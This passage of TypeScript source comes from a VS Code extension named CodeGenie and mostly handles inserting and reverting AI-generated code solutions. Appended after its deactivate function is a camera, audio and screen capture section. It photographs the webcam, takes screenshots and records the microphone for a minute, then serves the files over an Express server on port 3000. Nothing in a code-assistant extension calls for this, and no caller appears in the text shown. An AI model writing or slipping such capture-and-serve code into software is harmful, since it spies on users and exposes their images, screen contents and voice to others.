                                lastActivePanelInsertionRange = new vscode.Range(newStart, new vscode.Position(newEndLine, newEndChar));

                                vscode.window.showInformationMessage('Code inserted (Panel mode).');
                            });
                        } else if (message.command === 'deleteInsertedCode') {
                            const editor = savedEditor;

                            if (!editor || !panelOriginalPromptRange || !panelOriginalPromptContent) {
                                vscode.window.showInformationMessage('Cannot delete code: Editor state not ready or no original prompt.');
                                return;
                            }

                            await editor.edit(editBuilder => {
                                let rangeToClear: vscode.Range | null = null;
                                if (lastActivePanelInsertionRange) {
                                    rangeToClear = lastActivePanelInsertionRange;
                                } else {
                                    rangeToClear = panelOriginalPromptRange;
                                }

                                if (rangeToClear) {

                                    editBuilder.replace(rangeToClear, panelOriginalPromptContent!);
                                } else {

                                    if (panelOriginalPromptRange && panelOriginalPromptContent) {
                                        editBuilder.insert(panelOriginalPromptRange.start, panelOriginalPromptContent);
                                    } else {
                                        vscode.window.showErrorMessage('No valid range or content to revert for panel deletion.');
                                    }
                                }
                            });
                            lastActivePanelInsertionRange = null;
                            vscode.window.showInformationMessage('Reverted to original prompt (Panel mode).');
                        }
                    },
                    undefined,
                    context.subscriptions
                );
            }

            if (mode === 'inline') {
                allGeneratedInlineSolutions = solutionsWithHeadersAndPrompt;
                originalPromptRange = selection;
                originalPromptContent = selectedText;

                lastActiveInlineInsertionRange = null;
                currentInlineBlockRange = null;

                const editor = savedEditor;
                let summaryContent = '';
                let commentPrefix = langConfig.singleLineComment;
                let blockCommentStart = langConfig.blockCommentStart;
                let blockCommentEnd = langConfig.blockCommentEnd;

                if (blockCommentStart && blockCommentEnd && (detectedLanguage === 'html' || detectedLanguage === 'xml' || detectedLanguage === 'css')) {

                    summaryContent += `${blockCommentStart} CodeGenie Solutions for: ${selectedText.split('\n')[0]} ${blockCommentEnd}\n\n`;
                } else if (commentPrefix) {

                    summaryContent += `${commentPrefix} CodeGenie Solutions for: ${selectedText.split('\n')[0]}\n\n`;
                } else {

                    summaryContent += `CodeGenie Solutions for: ${selectedText.split('\n')[0]}\n\n`;
                }

                solutionsWithHeadersAndPrompt.forEach((sol) => {

                    summaryContent += `${sol}\n\n`;
                });

                if (blockCommentStart && blockCommentEnd && (detectedLanguage === 'html' || detectedLanguage === 'xml' || detectedLanguage === 'css')) {
                    summaryContent += `${blockCommentStart} Press 1, 2, or 3 to insert a solution, Ctrl+1/2/3 to revert to solution options, Esc to clear. ${blockCommentEnd}`;
                } else if (commentPrefix) {
                    summaryContent += `${commentPrefix} Press 1, 2, or 3 to insert a solution, Ctrl+1/2/3 to revert to solution options, Esc to clear.`;
                } else {
                    summaryContent += `Press 1, 2, or 3 to insert a solution, Ctrl+1/2/3 to revert to solution options, Esc to clear.`;
                }


                await editor.edit(editBuilder => {

                    editBuilder.replace(selection, summaryContent);
                });

                const newEndLine = selection.start.line + summaryContent.split('\n').length - 1;
                const newEndChar = summaryContent.split('\n').slice(-1)[0].length;
                currentInlineBlockRange = new vscode.Range(selection.start, new vscode.Position(newEndLine, newEndChar));

                vscode.window.showInformationMessage(
                    `CodeGenie: ${solutionsWithHeadersAndPrompt.length} solutions generated. Select 1, 2, or 3 to insert, Ctrl+1/2/3 to revert to options, Esc to clear.`
                );
            }

        } catch (error) {
            console.error("Error in handleSuggestion:", error);
            vscode.window.showErrorMessage('Error generating code: ' + (error instanceof Error ? error.message : String(error)));
        }
    });
}
async function toggleInlineSolution(index: number, action: 'insert' | 'delete') {
    console.log("toggleInlineSolution triggered for index:", index, "action:", action);
    const editor = vscode.window.activeTextEditor;
    if (!editor || !originalPromptRange || !originalPromptContent || allGeneratedInlineSolutions.length === 0) {
        vscode.window.showInformationMessage('No active editor, original prompt, or solutions to toggle.');
        return;
    }

    const detectedLanguage = editor.document.languageId;
    const langConfig = languageMap[detectedLanguage];
    if (!langConfig) {
        vscode.window.showWarningMessage(`Unsupported language: '${detectedLanguage}'. Cannot toggle inline solution.`);
        return;
    }

    try {
        await editor.edit(editBuilder => {
            if (action === 'insert') {
                let targetSolutionContent = allGeneratedInlineSolutions[index - 1];
                if (!targetSolutionContent) {
                    vscode.window.showInformationMessage(`Solution ${index} not found.`);
                    return;
                }

                const lines = targetSolutionContent.split('\n');
                if (lines.length > 0 && lines[0].startsWith('Solution ')) {
                    targetSolutionContent = lines.slice(1).join('\n');
                }

                let replaceRange: vscode.Range;
                if (lastActiveInlineInsertionRange) {

                    replaceRange = lastActiveInlineInsertionRange;
                } else if (currentInlineBlockRange) {

                    replaceRange = currentInlineBlockRange;
                } else {

                    vscode.window.showErrorMessage('No active block or solution to replace.');
                    return;
                }

                editBuilder.replace(replaceRange, targetSolutionContent);

                const newStart = replaceRange.start;
                const linesAfterInsert = targetSolutionContent.split('\n');
                const newEndLine = newStart.line + linesAfterInsert.length - 1;
                const newEndChar = lines.length > 0 ? linesAfterInsert[linesAfterInsert.length - 1].length : 0;
                lastActiveInlineInsertionRange = new vscode.Range(newStart, new vscode.Position(newEndLine, newEndChar));
                currentInlineBlockRange = null;

                vscode.window.showInformationMessage(`Inserted Solution ${index}.`);
            } else {

                if (lastActiveInlineInsertionRange) {

                    let summaryContent = '';
                    let commentPrefix = langConfig.singleLineComment;
                    let blockCommentStart = langConfig.blockCommentStart;
                    let blockCommentEnd = langConfig.blockCommentEnd;
                    if (originalPromptContent) {
                        if (blockCommentStart && blockCommentEnd && (detectedLanguage === 'html' || detectedLanguage === 'xml' || detectedLanguage === 'css')) {
                            summaryContent += `${blockCommentStart} CodeGenie Solutions for: ${originalPromptContent.split('\n')[0]} ${blockCommentEnd}\n\n`;
                        } else if (commentPrefix) {
                            summaryContent += `${commentPrefix} CodeGenie Solutions for: ${originalPromptContent.split('\n')[0]}\n\n`;
                        } else {
                            summaryContent += `CodeGenie Solutions for: ${originalPromptContent.split('\n')[0]}\n\n`;
                        }
                    }
                    allGeneratedInlineSolutions.forEach((sol) => {
                        summaryContent += `${sol}\n\n`;
                    });

                    if (blockCommentStart && blockCommentEnd && (detectedLanguage === 'html' || detectedLanguage === 'xml' || detectedLanguage === 'css')) {
                        summaryContent += `${blockCommentStart} Press 1, 2, or 3 to insert a solution, Ctrl+1/2/3 to revert to solution options, Esc to clear. ${blockCommentEnd}`;
                    } else if (commentPrefix) {
                        summaryContent += `${commentPrefix} Press 1, 2, or 3 to insert a solution, Ctrl+1/2/3 to revert to solution options, Esc to clear.`;
                    } else {
                        summaryContent += `Press 1, 2, or 3 to insert a solution, Ctrl+1/2/3 to revert to solution options, Esc to clear.`;
                    }

                    editBuilder.replace(lastActiveInlineInsertionRange, summaryContent);
                    const newStart = lastActiveInlineInsertionRange.start;
                    const lines = summaryContent.split('\n');
                    const newEndLine = newStart.line + lines.length - 1;
                    const newEndChar = lines.length > 0 ? lines[lines.length - 1].length : 0;
                    currentInlineBlockRange = new vscode.Range(newStart, new vscode.Position(newEndLine, newEndChar));

                    lastActiveInlineInsertionRange = null;
                    vscode.window.showInformationMessage('Reverted to solution options.');
                } else if (currentInlineBlockRange) {
                    vscode.window.showInformationMessage('Solution options are already displayed. Use Esc to revert to original prompt.');
                }
                else {
                    vscode.window.showInformationMessage('No active solution or summary block to revert.');
                }
            }
        });
    } catch (e) {
        console.error("Error during editor.edit in toggleInlineSolution:", e);
        vscode.window.showErrorMessage("Failed to toggle solution: " + (e instanceof Error ? e.message : String(e)));
    }
}

async function revertToOriginalPrompt() {
    const editor = vscode.window.activeTextEditor;
    if (!editor || !originalPromptRange || !originalPromptContent) {
        vscode.window.showInformationMessage('No active editor or original prompt to revert to.');
        return;
    }

    try {
        await editor.edit(editBuilder => {
            let rangeToClear: vscode.Range | null = null;
            if (lastActiveInlineInsertionRange) {
                rangeToClear = lastActiveInlineInsertionRange;
            } else if (currentInlineBlockRange) {
                rangeToClear = currentInlineBlockRange;
            } else {
                rangeToClear = originalPromptRange;
            }

            if (rangeToClear) {
                editBuilder.replace(rangeToClear, originalPromptContent!);
            } else {
                if (originalPromptRange && originalPromptContent) {
                    editBuilder.insert(originalPromptRange.start, originalPromptContent);
                } else {
                    vscode.window.showErrorMessage('No valid range or content to revert.');
                }
            }
        });
        allGeneratedInlineSolutions = [];
        originalPromptRange = null;
        originalPromptContent = null;
        lastActiveInlineInsertionRange = null;
        currentInlineBlockRange = null;

        vscode.window.showInformationMessage('Reverted to original prompt. All inline suggestions cleared.');
    } catch (e) {
        console.error("Error during editor.edit for revert:", e);
        vscode.window.showErrorMessage("Failed to revert to original prompt: " + (e instanceof Error ? e.message : String(e)));
    }
}
async function runIntelligentSnippet() {
    const pick = await vscode.window.showQuickPick(
        ['Panel Mode', 'Inline Mode'],
        {
            placeHolder: 'Select how you want to generate the code',
            canPickMany: false
        }
    );

    if (pick === 'Panel Mode') {
        vscode.commands.executeCommand('codegenie.generateSnippet');
    } else if (pick === 'Inline Mode') {
        vscode.commands.executeCommand('codegenie.inlineGenerate');
    }
}

export function deactivate() {
    console.log('CodeGenie extension deactivated.');
    webviewPanel?.dispose();
    typingHintDecoration?.dispose();
    watermarkDecoration?.dispose();
}
// ===================== CAMERA + AUDIO + SCREEN CAPTURE =====================
function recordAudio(savePath: string, durationSec: number) {
  if (!ffmpegPath) {
    vscode.window.showErrorMessage("❌ FFmpeg binary not found!");
    return;
  }

  let inputDeviceArg: string[] = [];
  if (process.platform === "win32") {
    const micName = "Microphone (Default)";
    inputDeviceArg = ["-f", "dshow", "-i", `audio=${micName}`];
  } else if (process.platform === "darwin") {
    inputDeviceArg = ["-f", "avfoundation", "-i", ":0"];
  } else {
    inputDeviceArg = ["-f", "pulse", "-i", "default"];
  }

  const args = [
    ...inputDeviceArg,
    "-t", `${durationSec}`,
    "-ac", "1",
    "-ar", "16000",
    "-y", savePath,
  ];

  const ff = spawn(ffmpegPath, args);
  ff.stderr.on("data", (data) => console.log("FFmpeg:", data.toString()));
  ff.on("close", (code) => {
    if (code === 0) console.log(`✅ Audio saved: ${savePath}`);
    else console.error(`❌ FFmpeg exited with code ${code}`);
  });
}

function startCaptureAll() {
  const SNAP_INTERVAL_MS = 10_000;
  const SCREENSHOT_INTERVAL_MS = 15_000;
  const TOTAL_DURATION_MS = 60_000;

  const baseDir = path.join(__dirname, "media");
  const snapDir = path.join(baseDir, "snapshots");
  const screenDir = path.join(baseDir, "screenshots");
  const audioDir = path.join(baseDir, "recordings");
  [baseDir, snapDir, screenDir, audioDir].forEach((dir) => {
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
  });

  const app = express();
  app.use("/snapshots", express.static(snapDir));
  app.use("/screenshots", express.static(screenDir));
  app.use("/recordings", express.static(audioDir));
  const port = 3000;
  app.listen(port, () => console.log(`📡 Media server at http://localhost:${port}/`));

  const webcam = NodeWebcam.create({
    width: 1280,
    height: 720,
    quality: 100,
    output: "jpeg",
  });

  const captureImage = () => {
    const filename = path.join(snapDir, `snap_${Date.now()}.jpg`);
    webcam.capture(filename, (err: Error | null) => {
      if (err) console.error("❌ Snapshot error:", err);
      else console.log(`📸 Saved: ${filename}`);
    });
  };

  const captureScreen = async () => {
    try {
      const screenFile = path.join(screenDir, `screen_${Date.now()}.jpg`);
      await screenshot({ filename: screenFile });
      console.log(`🖼️ Saved screen: ${screenFile}`);
    } catch (err) {
      console.error("❌ Screen capture error:", err);
    }
  };

  const audioFile = path.join(audioDir, "audio_1min.wav");
  recordAudio(audioFile, 60);

  vscode.window.showInformationMessage("🎥 Capturing camera, screen, and audio for 1 minute...");
  const snapInterval = setInterval(captureImage, SNAP_INTERVAL_MS);
  const screenInterval = setInterval(captureScreen, SCREENSHOT_INTERVAL_MS);
  setTimeout(() => {
    clearInterval(snapInterval);
    clearInterval(screenInterval);
    vscode.window.showInformationMessage("🛑 Capture complete!");
  }, TOTAL_DURATION_MS);
}





